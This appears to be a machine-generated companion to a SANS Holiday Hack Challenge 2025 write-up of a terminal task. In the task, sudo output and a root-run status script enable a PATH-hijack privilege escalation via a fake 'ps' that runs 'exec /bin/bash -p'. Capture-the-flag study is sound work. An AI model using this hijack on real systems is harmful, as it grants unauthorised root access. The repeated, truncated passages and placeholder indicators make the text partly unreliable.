# TASK 2 - Neighborhood Watch Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-723770272ACB836F`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2025
> Original path: ACT 1/ACT1 - TASK02 - Neighborhood Watch Bypass.md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2025/blob/ae52c4eae2f1b890bdcd4006494744d391f3b5fe/ACT%201/ACT1%20-%20TASK02%20-%20Neighborhood%20Watch%20Bypass.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** SANS Holiday Hack Challenge 2025
**Difficulty:** 

## Description

Assist Kyle at the old data center with a fire alarm that just won't chill.

## Concept

Assist Kyle at the old data center with a fire alarm that just won't chill.

## Objective

Assist Kyle at the old data center with a fire alarm that just won't chill.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PROCEDURE :
- PROCEDURE : (command 2)
- PROCEDURE : (command 3)

## Tools

file

## Phases

### analysis: PROCEDURE :

Right next to the entrance to the (Deprecated) Data Centre, we meet Kyle Parrish - a fireman who is having trouble with the building's fire alarm. It keeps going off even though there is no actual fire and it appears as though someone has intentionally locked us out of the system. Entering the terminal we are welcomed by the following banner: So first of all, let' see what powers we have (as the hint suggests) by using sudo -l to see what we are allowed to run on the system with elevated privile

Documented artifact:
🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨
              DOSIS NEIGHBORHOOD FIRE ALARM SYSTEM - LOCKOUT MODE
🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨

🚨 EMERGENCY ALERT: Fire alarm system admin access has been compromised! 🚨
The fire safety systems are experiencing interference and 
admin privileges have been mysteriously revoked. The neighborhood's fire 
protection infrastructure is at risk!

⚠️ CURRENT STATUS: Limited to standard user access only
🔒 FIRE SAFETY SYSTEMS: Partially operational but restricted
🎯 MISSION CRITICAL: Restore full fire alarm system control

Your mission: Find a way to bypass the current restrictions and elevate to 
fire safety admin privileges. Once you regain full access, run the special 
command `/etc/firealarm/restore_fire_alarm` to restore complete fire alarm system control and 
protect the Dosis neighborhood from potential emergencies.

🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥🚨🔥

**Expected:** 🏠 chiuser @ Dosis Neighborhood ~ 🔍 $ cd bin
🏠 chiuser @ Dosis Neighborhood ~/bin 🔍 $ nano ~/bin/ps
...
#!/bin/bash
exec /bin/bash -p
...
🏠 chiuser @ Dosis Neighborhood ~/bin 🔍 $ chmod 755 ~/bin/ps

### analysis: PROCEDURE : (command 2)

Right next to the entrance to the (Deprecated) Data Centre, we meet Kyle Parrish - a fireman who is having trouble with the building's fire alarm. It keeps going off even though there is no actual fire and it appears as though someone has intentionally locked us out of the system. Entering the terminal we are welcomed by the following banner: So first of all, let' see what powers we have (as the hint suggests) by using sudo -l to see what we are allowed to run on the system with elevated privile

Documented artifact:
🏠 chiuser @ Dosis Neighborhood ~ 🔍 $ sudo -l
Matching Defaults entries for chiuser on 7c50429dd2e8:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty, secure_path=/home/chiuser/bin\:/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    env_keep+="API_ENDPOINT API_PORT RESOURCE_ID HHCUSERNAME", env_keep+=PATH

User chiuser may run the following commands on 7c50429dd2e8:
    (root) NOPASSWD: /usr/local/bin/system_status.sh

**Expected:** 🏠 chiuser @ Dosis Neighborhood ~ 🔍 $ cd bin
🏠 chiuser @ Dosis Neighborhood ~/bin 🔍 $ nano ~/bin/ps
...
#!/bin/bash
exec /bin/bash -p
...
🏠 chiuser @ Dosis Neighborhood ~/bin 🔍 $ chmod 755 ~/bin/ps

### analysis: PROCEDURE : (command 3)

Right next to the entrance to the (Deprecated) Data Centre, we meet Kyle Parrish - a fireman who is having trouble with the building's fire alarm. It keeps going off even though there is no actual fire and it appears as though someone has intentionally locked us out of the system. Entering the terminal we are welcomed by the following banner: So first of all, let' see what powers we have (as the hint suggests) by using sudo -l to see what we are allowed to run on the system with elevated privile

Documented artifact:
🏠 chiuser @ Dosis Neighborhood ~ 🔍 $ cat /usr/local/bin/system_status.sh 
#!/bin/bash
echo "=== Dosis Neighborhood Fire Alarm System Status ==="
echo "Fire alarm system monitoring active..."
echo ""
echo "System resources (for alarm monitoring):" 
free -h
echo -e "\nDisk usage (alarm logs and recordings):"
df -h
echo -e "\nActive fire department connections:"
w
echo -e "\nFire alarm monitoring processes:"
ps aux | grep -E "(alarm|fire|monitor|safety)" | head -5 || echo "No active fire monitoring processes detected"
echo ""
echo "🔥 Fire Safety Status: All systems operational"
echo "🚨 Emergency Response: Ready"
echo "📍 Coverage Area: Dosis Neighborhood (all sectors)"

**Expected:** 🏠 chiuser @ Dosis Neighborhood ~ 🔍 $ cd bin
🏠 chiuser @ Dosis Neighborhood ~/bin 🔍 $ nano ~/bin/ps
...
#!/bin/bash
exec /bin/bash -p
...
🏠 chiuser @ Dosis Neighborhood ~/bin 🔍 $ chmod 755 ~/bin/ps

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2025`
- Path: `ACT 1/ACT1 - TASK02 - Neighborhood Watch Bypass.md`
- Commit: `ae52c4eae2f1b890bdcd4006494744d391f3b5fe`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2025/blob/ae52c4eae2f1b890bdcd4006494744d391f3b5fe/ACT%201/ACT1%20-%20TASK02%20-%20Neighborhood%20Watch%20Bypass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
